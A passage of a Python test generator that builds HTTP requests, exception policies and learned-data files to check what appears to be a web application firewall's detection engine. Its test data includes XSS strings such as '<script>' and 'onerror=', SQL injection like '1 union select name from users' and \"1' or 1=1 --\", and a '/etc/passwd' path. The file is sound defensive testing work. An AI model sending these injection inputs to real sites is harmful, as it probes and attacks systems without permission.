    param pre progress q rp rt ruby s samp script section select small source video span strike strong style sub summary
    sup table tbody td textarea tfoot th thead time title tr track tt u var wbr event-source math svg
""".split()


def tag_table(cases):
    """7.14: a text with such a tag is no XML."""
    for tag in HTML_TAGS:
        text = "<%s>x</%s>" % (tag, tag)
        of_body(cases, text, "7.14: " + tag, ("", text))
    for text in ("<TABLE>x</TABLE>", "<b/>xx", "<b c='d'>e</b>", "<b\n>e</b>", "< b>x</b>"):
        of_body(cases, text, "7.14: " + text, ("", text))
    for tag, name in (("b1", "b1"), ("b:c", "c"), ("b-c", "b-c"), ("table1", "table1"), ("tab", "tab")):
        of_body(cases, "<%s>x</%s>" % (tag, tag), "7.14: other " + tag, (name, "x"))


def type_table(cases):
    """8"""
    graphql = '{ user(id: "1<script>") { name } }'
    for body, found, types in (
        (
            multipart([("a", "1"), ("b", "2")]),
            exactly("body", ("a", "1"), ("b", "2")),
            {
                "multipart/form-data; boundary=C; boundary=B": True,
                "multipart/form-data; boundary=B; boundary=C": False,
                "multipart/form-data; BOUNDARY=B": True,
                "MULTIPART/FORM-DATA;boundary=B": True,
                "multipart/form-datax; boundary=B": True,
                "multipart/mixed; boundary=B": False,
                "multipart/form-data": False,
                "multipart/form-data; xboundary=B": False,
                "x multipart/form-data; boundary=B": False,
                "multipart/form-data+xml; boundary=B": False,
            },
        ),
        (
            json.dumps({"query": graphql}),
            has("body", "query.id", "1<script>"),
            {
                "application/json": True,
                "application/json-patch": True,
                "a/json": True,
                "a/b/JSON": True,
                "a/json; b=c": True,
                "a/jsonp": False,
                "json": False,
                "application/a+json": False,
                "application/json+xml": False,
            },
        ),
        (
            graphql,
            has("body", "id", "1<script>"),
            {
                "application/graphql": True,
                "APPLICATION/GRAPHQLx": True,
                "a/graphql": False,
                "application/graphql+xml": False,
            },
        ),
    ):
        for text, is_type in types.items():
            cases.add(
                "/", ("Content-Type", text), body=body, rule="8: " + text, expect=found if is_type else negate(found)
            )


def scanner_table(cases):
    for value, scanned in (
        ('"dark"', "dark"),
        ("'dark'", "dark"),
        ('"dark', '"dark'),
        ('""', ""),
        ('"', '"'),
        ("\"a'", "\"a'"),
    ):
        cases.add(
            "/",
            ("Cookie", "theme=" + value),
            rule="9 step 6: " + value,
            expect=lambda answer, scanned=scanned: (
                [record["scans"][-1]["input"] for record, where, *_ in values(answer) if where == "cookie"]
                == [b64(scanned)]
            ),
        )
    attack, name = quote(FINDINGS[1]).decode(), "%3Cscript%3E"

    def merged(location, is_merged):
        def test(answer):
            scans = next(record["scans"] for record, where, *_ in values(answer) if where == location)
            both = set(scans[0]["keywords"]) <= set(scans[1]["scored"]["keywords"])
            return [scan["of"] for scan in scans] == ["name", "value"] and both == is_merged

        return test

    cases.add("/?" + name + "=" + attack, rule="9 step 13", expect=merged("url_param", True))
    cases.add(
        "/",
        ("Referer", "https://example.com/?" + name + "=" + attack),
        rule="9 step 13: referer",
        expect=merged("referer_param", False),
    )
    cases.add("/", ("Cookie", "<script>=" + FINDINGS[0]), rule="9 step 13: cookie", expect=merged("cookie", False))

    # 9.1
    code = quote(b64("hello <script>")).decode()
    for rule, expect, uri, *headers in (
        ("parameters", scans_of("url_param", "v", "nv", "v", "nv"), "/?a=1&A=1&a%5bb%5d=1&a%20b=1"),
        ("base64", scans_of("url_param", "nv"), "/?A=" + code),
        ("deeper", scans_of("url_param", "v"), "/?A={%22b%22:%22c%22}"),
        ("part of a path", scans_of("url", "v", "nv"), "/a#b"),
        ("cookies", scans_of("cookie", "v", "nv", "v"), "/", ("Cookie", "A=1; <b=1; c=1")),
        ("referer", scans_of("referer_param", "v", "nv"), "/", ("Referer", "https://example.com/?A=1&%3Cb=1")),
        ("header", scans_of("header", "v", "v"), "/", ("X<b", "1")),
    ):
        cases.add(uri, *headers, rule="9.1: " + rule, expect=expect)
    cases.add("/", FORM, body="A=1&%3Cb=1&c=1", rule="9.1: body", expect=scans_of("body", "v", "v", "v"))

    # 9.2
    report = {
        "blocked-uri": "https://example.com/<script>",
        "script-sample": "alert(1)",
        "original-policy": "default-src 'self'; report-uri /a",
        "document-uri": "https://example.com/<script>",
    }

    def ignored(*names):
        return lambda answer: (
            [
                name.decode()
                for record, _, name, _ in values(answer)
                for scan in record["scans"]
                if scan["scored"] and scan["scored"]["ignored"]
            ]
            == ["csp-report." + name for name in names]
        )

    cases.add(
        "/",
        body=json.dumps({"csp-report": report}),
        rule="9.2 step 7",
        expect=ignored("blocked-uri", "script-sample", "original-policy"),
    )
    cases.add("/", FORM, body="csp-report.blocked-uri=%3Cb&a=1", rule="9.2 step 7: no JSON", expect=ignored())

    # 9.3 and 9.4
    names = ("load", "error", "click", "focus", "blur", "change", "submit", "reset")
    events = " ".join("on%s=a" % name for name in names)

    def test_events(answer):
        (scan,) = [scan for record, where, *_ in values(answer) if where == "url_param" for scan in record["scans"]]
        equal, error = b64("="), b64("onerror=")
        return (
            len(scan["patterns"]["regex_xss_1"]) == 5
            and {equal, error} <= set(scan["scored"]["keywords"])
            and equal not in scan["scored"]["after_filter"]
            and error in scan["scored"]["after_filter"]
        )

    cases.add("/?q=" + quote(events).decode(), rule="9.3 step 6, and 5 matches of 9.4", expect=test_events)


def long_values(cases):
    """Longer than one part of a value, 16384 to 65536 bytes."""
    for size in (16383, 16384, 16385, 40000, 65536, 70000, 140000):
        text = ("lorem ipsum dolor sit amet " * (size // 27 + 1))[:size]
        for body in (
            text,
            "a=" + text.replace(" ", "+") + "&b=1",
            json.dumps({"a": text, "b": 1}),
            "<a>" + text + "</a>",
        ):
            body = raw(body)
            cases.add("/", body=[body[i : i + 65536] for i in range(0, len(body), 65536)])
        text = raw(text[: size // 2] + " 1 union select name from users " + text[size // 2 :])
        cases.add("/", body=[text[i : i + 50000] for i in range(0, len(text), 50000)])
    cases.add("/", boundary(), body=multipart([("a", "x" * 20000), ("b", "<script>")]))
    cases.add("/?q=" + "a" * 20000)
    cases.add("/?" + "&".join("p%d=%d" % (i, i) for i in range(300)))
    cases.add("/", ("Cookie", "; ".join("c%d=%d" % (i, i) for i in range(100))))


def wrap(source, value):
    """Puts a value into a random format."""
    value = raw(value)
    text = value.decode("latin-1")
    kind = source.randrange(9)
    if kind == 0:
        return json.dumps({source.choice(("a", "b.c", "", "D")): text, "n": source.randrange(100)})
    if kind == 1:
        return json.dumps(
            [text, source.choice(PLAIN + FINDINGS) if source.random() < 0.3 else 1], default=lambda b: "x"
        )
    if kind == 2:
        return b"a=" + quote(value) + b"&" + raw(source.choice("bcd")) + b"=1"
    if kind == 3:
        return b64(value)
    if kind == 4:
        return quote(value)
    if kind == 5:
        return b"<item><b c='1'>" + value + b"</b></item>"
    if kind == 6:
        return raw(source.choice((";", "|", ",", "&", " "))).join((b"a", value, b"b"))
    if kind == 7:
        return b's:%d:"' % len(value) + value + b'";'
    return b"https://example.com/a?b=" + quote(value) + b"&c=1"


def mixed(cases, source, count):
    """Random requests: some values in some formats in some places."""
    for _ in range(count):

        def value():
            result = source.choice(FINDINGS if source.random() < 0.35 else PLAIN)
            for _ in range(source.choice((0, 0, 1, 1, 2, 3))):
                result = wrap(source, result)
            result = raw(result)
            if source.random() < 0.05 and result:
                at = source.randrange(len(result))
                result = result[:at] + bytes([source.randrange(256)]) + result[at + 1 :]
            return result

        def fields(separator):
            names = source.sample(NAMES_OF_FIELDS, source.randint(1, 3))
            return separator.join(quote(name) + b"=" + quote(value()) for name in names)

        uri = b"/" + b"/".join(
            source.choice((b"a", b"b", b"users", b"42", b"index.html", b"API")) for _ in range(source.randint(0, 3))
        )
        if source.random() < 0.7:
            uri += b"?" + fields(b"&")
        headers = source.sample(CLEAN, source.randint(0, 4))
        if source.random() < 0.4:
            headers.append(("Cookie", fields(b"; ")))
        if source.random() < 0.2:
            headers.append(("Referer", b"https://example.com/a?" + fields(b"&")))
        if source.random() < 0.3:
            headers.append(
                (source.choice(("X-Note", "X-Data", "Priority")), value().replace(b"\r", b"").replace(b"\n", b""))
            )
        body = b""
        if source.random() < 0.5:
            kind = source.randrange(4)
            headers = [header for header in headers if header[0] != "Content-Type"]
            if kind == 0:
                headers.append(FORM)
                body = fields(b"&")
            elif kind == 1:
                headers.append(JSON)
                body = raw(json.dumps({source.choice("abc"): value().decode("latin-1"), "z": {"y": [1, "x"]}}))
            elif kind == 2:
                headers.append(boundary())
                body = multipart([(source.choice("abc"), value()), ("file", value())])
            else:
                body = value()
        cuts = sorted({source.randint(0, len(body)) for _ in range(source.randint(0, 2))} | {0, len(body)})
        cases.add(
            uri,
            *headers,
            body=[body[start:end] for start, end in zip(cuts, cuts[1:])],
            source=source.choice(("192.0.2.1", "198.51.100.7", "2001:db8::1")),
        )


def make_requests():
    source = random.Random(1)
    cases = Cases()
    uri_rules(cases)
    header_rules(cases)
    decoder_rules(cases)
    base64_rules(cases, source)
    content_type_rules(cases)
    scanner_rules(cases)
    for table in (
        uri_table,
        header_table,
        name_table,
        value_table,
        base64_table,
        decoder_table,
        json_table,
        tag_table,
        type_table,
        scanner_table,
    ):
        table(cases)
    long_values(cases)
    mixed(cases, source, 1500)
    return cases


# One exception of each kind.


def condition(key, *patterns):
    return {"type": "condition", "op": "equals", "key": key, "value": list(patterns)}


def operator(op, *items):
    return {"type": "operator", "op": op, "items": list(items)}


def make_policy():
    exceptions = [
        (condition("paramName", "skipped"), "ignore"),
        (operator("and", condition("url", "/edit/.+"), condition("paramName", "content")), "ignore"),
        (operator("and", condition("paramName", "words"), condition("indicator", "select", "union")), "ignore"),
        # two for one parameter
        (operator("and", condition("paramName", "words"), condition("indicator", "from")), "ignore"),
        (operator("and", condition("paramValue", ".*harmless.*"), condition("paramLocation", "body")), "ignore"),
        (
            operator("and", condition("paramLocation", "cookie"), condition("hostName", "shop\\.example\\.com")),
            "ignore",
        ),
        (condition("indicator", "<script"), "ignore"),
        (condition("url", "/open(/.*)?"), "accept"),
        (
            operator("and", condition("sourceIP", "198.51.100.0/24", "2001:db8:1::/48"), condition("method", "PUT")),
            "accept",
        ),
        (operator("and", condition("headerName", "x-monitor"), condition("headerValue", "yes")), "accept"),
        (condition("sourceIdentifier", "203.0.113.5"), "accept"),
        (operator("or", condition("url", "/closed"), condition("sourceIP", "203.0.113.0/28")), "reject"),
        (
            operator(
                "and",
                condition("url", "/closed/.*"),
                condition("paramName", "token"),
                condition("method", "POST", "PATCH"),
            ),
            "reject",
        ),
        (operator("and", condition("url", "/quiet"), condition("paramName", "q")), "log"),
        (
            operator(
                "or",
                condition("paramName", "either"),
                operator("and", condition("url", "/a"), condition("paramName", "or")),
            ),
            "ignore",
        ),
    ]
    return {
        "exceptions": [
            {
                "match": match,
                "behavior": {
                    "id": "00000000-0000-4000-8000-%012d" % number,
                    "key": "log" if action == "log" else "action",
                    "value": "ignore" if action == "log" else action,
                },
            }
            for number, (match, action) in enumerate(exceptions, 1)
        ]
    }


def skipped(name):
    """The exception leaves out the parameter: it is scanned, but it is no finding."""
    return lambda answer: any(
        record["skipped"] and record["scans"][-1]["scored"]["ignored"]
        for record, _, key, _ in values(answer)
        if key == raw(name) and record["scans"][-1]["scored"]
    )


def filtered(name, *keywords):
    return lambda answer: any(
        set(map(b64, keywords)) <= set(record["scans"][-1]["scored"]["filtered"])
        for record, _, key, _ in values(answer)
        if key == raw(name) and record["scans"][-1]["scored"]
    )


def verdict(word, place=None):
    return lambda answer: set(answer["verdict"].values()) == {word} and set(answer["blocked_at"].values()) == {place}


def make_policy_requests():
    source = random.Random(2)
    cases = Cases()
    attack = quote(FINDINGS[1]).decode()
    for rule, expect, uri, headers, more in (
        ("ignore a name", skipped("skipped"), "/?skipped=" + attack, (), {}),
        ("ignore a name in the body", skipped("skipped"), "/", (FORM,), {"body": "a=1&skipped=" + attack}),
        ("ignore only this name", verdict("block", "head"), "/?skipped=1&other=" + attack, (), {}),
        ("ignore a name on a path", skipped("content"), "/edit/5?content=" + attack, (), {}),
        ("ignore a name on another path", verdict("block", "head"), "/view/5?content=" + attack, (), {}),
        ("path with ;", skipped("content"), "/edit/5;x?content=" + attack, (), {}),
        ("path with ; and a parameter", verdict("block", "head"), "/edit/5;a=" + attack + "/content", (), {}),
        ("path behind ;", verdict("block", "head"), "/view;/../edit/5?content=" + attack, (), {}),
        ("ignore indicators", filtered("words", "from"), "/?words=" + attack, (), {}),
        ("ignore indicators elsewhere", verdict("block", "head"), "/?other=" + attack, (), {}),
        ("ignore a value", skipped("a"), "/", (FORM,), {"body": "a=harmless+" + attack + "&b=1"}),
        ("ignore a location", skipped("a"), "/", (("Cookie", "a=" + attack),), {"host": "shop.example.com"}),
        ("ignore a location, other host", verdict("block", "head"), "/", (("Cookie", "a=" + attack),), {}),
        ("ignore an indicator", filtered("a", "<script"), "/?a=<script>", (), {}),
        ("accept a path", verdict("pass"), "/open/a?b=" + attack, (), {}),
        ("accept a path, the body", verdict("pass"), "/open", (FORM,), {"body": "a=1&b=" + attack}),
        ("accept a source", verdict("pass"), "/?a=" + attack, (), {"source": "198.51.100.9", "method": "PUT"}),
        (
            "accept a source of the second network",
            verdict("pass"),
            "/?a=" + attack,
            (),
            {"source": "2001:db8:1::5", "method": "PUT"},
        ),
        ("accept a source, other method", verdict("block", "head"), "/?a=" + attack, (), {"source": "198.51.100.9"}),
        ("accept a header", verdict("pass"), "/?a=" + attack, (("X-Monitor", "yes"),), {}),
        ("accept a header, other value", verdict("block", "head"), "/?a=" + attack, (("X-Monitor", "no"),), {}),
        ("accept a source identifier", verdict("pass"), "/?a=" + attack, (), {"source_identifier": "203.0.113.5"}),
        ("accept a limit", verdict("pass"), "/open/" + "a" * 33000, (), {}),
        ("reject a path", verdict("block", "head"), "/closed", (), {}),
        ("reject a network", verdict("block", "head"), "/", (), {"source": "203.0.113.5"}),
        ("reject outside the network", verdict("pass"), "/", (), {"source": "203.0.113.16"}),
        ("reject at the end", verdict("block", "end"), "/closed/a", (FORM,), {"body": "token=1&b=2"}),
        ("reject, other method", verdict("pass"), "/closed/a", (FORM,), {"body": "token=1&b=2", "method": "PUT"}),
        ("accept and reject", verdict("block", "head"), "/closed", (("X-Monitor", "yes"),), {}),
        ("no log", verdict("block", "head"), "/quiet?q=" + attack, (), {}),
        ("either", skipped("either"), "/?either=" + attack, (), {}),
        ("or", skipped("or"), "/a?or=" + attack, (), {}),
        ("not or", verdict("block", "head"), "/b?or=" + attack, (), {}),
    ):
        cases.add(uri, *headers, rule=rule, expect=expect, **more)
    names = ("skipped", "content", "words", "either", "or", "token", "a", "harmless", "q")
    paths = (
        "/",
        "/edit/5",
        "/edit/",
        "/open",
        "/open/b",
        "/openly",
        "/closed",
        "/closed/a",
        "/quiet",
        "/a",
        "/edit/5;v=1",
        "/view;w",
    )
    while len(cases.lines) < 700:

        def fields(separator):
            return separator.join(
                name + "=" + quote(source.choice(FINDINGS + PLAIN)).decode()
                for name in source.sample(names, source.randint(1, 3))
            )

        headers, more = [], {}
        if source.random() < 0.3:
            headers.append(("Cookie", fields("; ")))
        if source.random() < 0.15:
            headers.append(("X-Monitor", source.choice(("yes", "no", "YES"))))
        if source.random() < 0.4:
            headers.append(FORM)
            more["body"] = fields("&") + "&z=1"
        elif source.random() < 0.2:
            headers.append(JSON)
            more["body"] = json.dumps({source.choice(names): source.choice(FINDINGS), "z": "harmless select from"})
        if source.random() < 0.3:
            more["source"] = source.choice(
                ("198.51.100.1", "203.0.113.5", "203.0.113.20", "2001:db8:1::1", "2001:db8:2::1")
            )
        if source.random() < 0.1:
            more["source_identifier"] = source.choice(("203.0.113.5", "203.0.113.6"))
        if source.random() < 0.3:
            more["method"] = source.choice(("PUT", "PATCH", "POST", "GET"))
        if source.random() < 0.2:
            more["host"] = "shop.example.com"
        cases.add(source.choice(paths) + "?" + fields("&"), *headers, **more)
    return cases


# What the engine has learned: the types of parameters, and keywords that are usual there.

LEARNED = {
    "types": {
        "url_param#q": ["html_input"],
        "body#q": ["html_input"],
        "body#page": ["html_input"],
        "cookie#page": ["html_input"],
        "url_param#pipes": ["pipes"],
        "url_param#semicolons": ["semicolon_delimiter"],
        "url_param#stars": ["asterisk_delimiter"],
        "url_param#commas": ["comma_delimiter"],
        "url_param#ands": ["ampersand_delimiter"],
        "body#list": ["comma_delimiter", "pipes"],
        "cookie#list": ["semicolon_delimiter"],
        "header#x-list": ["comma_delimiter"],
        "body#image": ["binary_input"],
        "body#/upload": ["binary_input"],
        "url_param#image": ["binary_input"],
        "url_param#file": ["local_file_path"],
        "body#file": ["local_file_path"],
        "url_param#link": ["urls"],
        "url_param#paths": ["local_file_path", "urls"],
        "url_param#text": ["free_text"],
        "body#text": ["free_text_french"],
        "url_param#code": ["base64"],
        "url_param#random": ["long_random_text"],
        "url_param#admin": ["administration_config"],
        "header#x-note": ["free_text"],
        "url#/wiki": ["free_text"],
        "url_param#strange": ["no_such_type"],
    },
    "keywords": {
        "url_param#q": ["select"],
        "url_param#words": ["select", "union", "from"],
        "body#words": ["<script", "alert("],
        "header#x-note": ["'", "--"],
        "cookie#words": ["select"],
        "url#/search/_num/union": ["union"],
        "body#/post": ["select"],
        "url#/docs#<script>": ["<script"],
        # a keyword of a type holds for all parameters with this type
        "html_input": ["<b", "onload="],
        "free_text": ["and"],
        "url_param#item._num.a": ["union"],
    },
}


def learned_file(values):
    """The format of the agent for its learned data."""
    return {
        "version": 3,
        "params": {
            "minSources": 10,
            "minIntervals": 5,
            "intervalDuration": 120,
            "ratioThreshold": 0.8,
            "learnPermanently": True,
            "maxMemoryUsage": 41943040,
        },
        "last_indicators_update": 0,
        "confidence_levels": [],
        "confident_sets": [
            {"key": key, "value": {"first": sorted(items), "second": 0}} for key, items in sorted(values.items())
        ],
        "latest_index": 0,
    }


def make_learned_requests():
    source = random.Random(3)
    cases = Cases()
    html = (
        '<html><body><p class="x">hello</p><a href="https://example.com/">a</a><script>alert(1)</script></body></html>'
    )
    small = "<b>bold</b> and <i>more</i>"
    url = "http://example.com/a"
    attack = quote(FINDINGS[1]).decode()
    for rule, expect, uri, headers, more in (
        ("decoder 4", ends("url_param", "html"), "/?q=" + quote(html).decode(), (), {}),
        ("decoder 4 in the body", ends("body", "html"), "/", (FORM,), {"body": b"a=1&page=" + quote(html)}),
        ("decoder 4 in a cookie", ends("cookie", "html"), "/", (("Cookie", b"page=" + quote(html)),), {}),
        ("decoder 4 not for this value", has("url_param", "q", "hello"), "/?q=hello", (), {}),
        ("decoder 4 not in other fields", hasnt("url_param", "r.html"), "/?r=" + quote(html).decode(), (), {}),
        ("decoder 13", ends("body", "PDF"), "/upload", (), {"body": PDF}),
        ("decoder 14", ends("body", "BinaryFileSkip"), "/upload", (), {"body": PNG}),
        (
            "decoder 14 in a part",
            has("body", "image.BinaryFileSkip"),
            "/",
            (boundary(),),
            {"body": multipart([("image", PNG), ("a", "1")])},
        ),
        ("decoder 15", ends("body", "text"), "/upload", (), {"body": BINARY}),
        (
            "decoder 15 in a part",
            has("body", "image.text"),
            "/",
            (boundary(),),
            {"body": multipart([("image", BINARY), ("a", "1")])},
        ),
        ("decoder 15 in a parameter", has("url_param", "image.text"), b"/?image=" + quote(BINARY), (), {}),
        ("decoder 17", ends("url_param", "b"), "/?pipes=" + quote("a=1|b=<script>|c=3").decode(), (), {}),
        ("decoder 18", ends("url_param", "pipe"), "/?pipes=" + quote("one|two|<script>").decode(), (), {}),
        ("decoder 19, pairs", ends("url_param", "b"), "/?semicolons=" + quote("a=1;b=<script>;c=3").decode(), (), {}),
        ("decoder 19", ends("url_param", "sem"), "/?semicolons=" + quote("one;two;<script>").decode(), (), {}),
        ("decoder 20, pairs", ends("url_param", "b"), "/?stars=a%3D1*b%3D2*c%3D3", (), {}),
        ("decoder 20", ends("url_param", "asterisk"), "/?stars=one*two*three", (), {}),
        ("decoder 21, pairs", ends("url_param", "b"), "/?commas=a%3D1,b%3D2,c%3D3", (), {}),
        ("decoder 21", ends("url_param", "comma"), "/?commas=one,two,three", (), {}),
        ("decoder 21 in a header", ends("header", "comma"), "/", (("X-List", "one,two,three"),), {}),
        ("decoder 22, pairs", ends("url_param", "b"), "/?ands=" + quote("a=1&b=2&c=3").decode(), (), {}),
        ("decoder 22", ends("url_param", "amp"), "/?ands=" + quote("one&two&three").decode(), (), {}),
        ("URL instead of a file", has("url_param", "file", url, kind="fixed"), "/?file=" + quote(url).decode(), (), {}),
        (
            "URL instead of a file, two types",
            has("url_param", "paths", url, kind="scanned"),
            "/?paths=" + quote(url).decode(),
            (),
            {},
        ),
        ("file", has("url_param", "file", "/var/a/b.txt"), "/?file=/var/a/b.txt", (), {}),
        ("filter by parameter", filtered("words", "select", "union", "from"), "/?words=" + attack, (), {}),
        ("filter in another parameter", verdict("block", "head"), "/?other=" + attack, (), {}),
        (
            "filter in the body",
            filtered("words", "<script"),
            "/",
            (FORM,),
            {"body": "a=1&words=" + quote(FINDINGS[6]).decode()},
        ),
        ("filter by path", filtered("", "select"), "/post", (), {"body": FINDINGS[1]}),
        ("filter by path of the URL", filtered("", "union"), "/search/42/union", (), {}),
        ("filter by type", filtered("q", "<b"), "/?q=" + quote(small).decode(), (), {}),
        (
            "filter by type, free text",
            filtered("text", "and"),
            "/?text=" + quote("this and that or select one from many").decode(),
            (),
            {},
        ),
        (
            "filter of a referer",
            filtered("words", "select", "union"),
            "/",
            (("Referer", "https://example.com/?words=" + attack),),
            {},
        ),
        (
            "10: referer by its path",
            filtered("", "<script"),
            "/",
            (("Referer", "https://example.com/docs#<script>"),),
            {},
        ),
        (
            "10: referer of another host",
            negate(filtered("", "<script")),
            "/",
            (("Referer", "https://example.org/docs#<script>"),),
            {},
        ),
        ("10: another path", negate(filtered("", "select")), "/other", (), {"body": FINDINGS[1]}),
        ("10: cookie", filtered("words", "select"), "/", (("Cookie", "words=" + attack),), {}),
        ("10: header", filtered("x-note", "'", "--"), "/", (("X-Note", "1' or 1=1 --"),), {}),
        (
            "7.5 row 4: referer",
            exactly("referer_param", ("q.html", "x"), ("q.html", "hello")),
            "/",
            (("Referer", b"https://example.com/?q=" + quote('<html><body><p class="x">hello</p></body></html>')),),
            {},
        ),
        (
            "7.5 row 17: | at the end",
            exactly("url_param", ("pipes.a", "1"), ("pipes.b", "2")),
            "/?pipes=" + quote("a=1|b=2|").decode(),
            (),
            {},
        ),
        ("7.5 row 18: another list", exactly("url_param", ("pipes", "one,two")), "/?pipes=one,two", (), {}),
        (
            "7.5 row 18: the first of two types",
            every(ends("body", "list.pipe"), negate(lambda answer: any(v["split"] for v in answer["values"]))),
            "/",
            (FORM,),
            {"body": "a=1&list=one|two|three"},
        ),
        (
            "7.5 row 21: the second of two types",
            exactly("body", ("a", "1"), ("list", "one,two,three")),
            "/",
            (FORM,),
            {"body": "a=1&list=one,two,three"},
        ),
        (
            "7.5 row 19: escapes",
            exactly("cookie", ("list.a", "1 2"), ("list.b", "A"), ("list.c", "3")),
            "/",
            (("Cookie", b"list=" + quote("a=1+2;b=%41;c=3")),),
            {},
        ),
        ("9 step 8: https", has("url_param", "file", kind="fixed"), "/?file=https://example.com/a", (), {}),
        ("9 step 8: upper case", has("url_param", "file", kind="scanned"), "/?file=HTTP://example.com/a", (), {}),
        ("9 step 8: ftp", has("url_param", "file", kind="scanned"), "/?file=ftp://example.com/a", (), {}),
        ("filter with a number", filtered("item.5.a", "union"), "/?item.5.a=" + attack, (), {}),
        ("unknown type", verdict("block", "head"), "/?strange=" + attack, (), {}),
        ("base64", ends("url_param", "#base64"), "/?code=" + b64("hello world select"), (), {}),
    ):
        cases.add(uri, *headers, rule=rule, expect=expect, **more)
    names = sorted({key.split("#")[1] for kind in LEARNED.values() for key in kind if "#" in key and "/" not in key})
    lists = [
        "a=1%sb=2",
        "a=1%sb=%%3Cscript%%3E%sc=3",
        "one%stwo%sthree",
        "a=1%sb",
        "%s",
        "a%s",
        "select%sunion%sfrom",
        "a=<script>%sb=2",
        "a=%%41%sb=%%c1",
    ]
    texts = [
        html,
        small,
        "<br>",
        "<b",
        "<p>a</p>" * 5,
        url,
        "https://example.com/a?b=1",
        "/etc/passwd",
        "C:\\a\\b.txt",
        "this is a text and it has words",
        "il est une fois",
        b64("hello world"),
        BINARY,
        PNG,
        PDF,
    ]
    for text in lists:
        texts += [text.replace("%s", separator).replace("%%", "%") for separator in "|;*,&"]
    while len(cases.lines) < 800:

        def value():
            return quote(source.choice(texts if source.random() < 0.7 else FINDINGS + PLAIN))

        name, other = (raw(name) for name in source.sample(names, 2))
        place = source.randrange(6)
        uri = b"/" + source.choice((b"", b"post", b"search/42", b"upload", b"wiki"))
        if place == 0:
            cases.add(uri + b"?" + name + b"=" + value() + b"&" + other + b"=" + value())
        elif place == 1:
            cases.add(uri, FORM, body=name + b"=" + value() + b"&" + other + b"=" + value())
        elif place == 2:
            cases.add(uri, ("Cookie", name + b"=" + value()))
        elif place == 3:
            text = source.choice(texts + FINDINGS)
            cases.add(uri, JSON, body=json.dumps({name.decode(): raw(text).decode("latin-1"), "z": 1}))
        elif place == 4:
            text = raw(source.choice(texts + FINDINGS)).replace(b"\r", b"").replace(b"\n", b"")
            cases.add(uri, (source.choice(("X-Note", "X-List")), text))
        else:
            cases.add(uri, boundary(), body=multipart([(name, source.choice(texts)), ("z", "1")]))
    return cases


MAKERS = dict(zip(NAMES, (make_requests, make_policy_requests, make_learned_requests)))


def write(folder, name, text):
    with open(os.path.join(folder, name), "w", encoding="ascii", newline="\n") as file:
        file.write(text)


def make(folder):
    os.makedirs(os.path.join(folder, "state"), exist_ok=True)
    for name, maker in MAKERS.items():
        write(folder, name + ".cases.jsonl", "".join(line + "\n" for line in maker().lines))
    write(folder, "policy.json", json.dumps(make_policy(), indent=1) + "\n")
    write(folder, "learned.json", json.dumps(LEARNED, indent=1) + "\n")
    write(folder, "state/4.data", json.dumps(learned_file(LEARNED["types"])) + "\n")
    write(folder, "state/5.data", json.dumps(learned_file(LEARNED["keywords"])) + "\n")


def check(folder):
    problems = 0
    for name, maker in MAKERS.items():
        cases = maker()
        with open(os.path.join(folder, name + ".oracle.jsonl"), encoding="ascii") as file:
            answers = [json.loads(line) for line in file]
        if [answer["id"] for answer in answers] != list(range(1, len(cases.lines) + 1)):
            print(f"{name}: not one answer for each request")
            problems += 1
            continue
        counts = collections.Counter()
        for answer in answers:
            if answer["error"] is not None or answer["regex_errors"] or "other_regex_errors" in answer:
                print(f"{name}: request {answer['id']} has no usable answer")
                problems += 1
                continue
            counts[answer["blocked_at"]["critical"] or answer["blocked_at"]["medium"] or "pass"] += 1
            rule, expect = cases.expected.get(answer["id"], (None, None))
            if expect is not None and not expect(answer):
                print(f"{name}: request {answer['id']} does not show the rule: {rule}")
                problems += 1
        print(f"{name}: {len(answers)} requests, {len(cases.expected)} rules, {dict(counts)}")
    return problems == 0


def main():
    if len(sys.argv) != 3 or sys.argv[1] not in ("make", "check"):
        sys.exit(__doc__)
    if sys.argv[1] == "make":
        make(sys.argv[2])
    elif not check(sys.argv[2]):
        sys.exit(1)


if __name__ == "__main__":
    main()
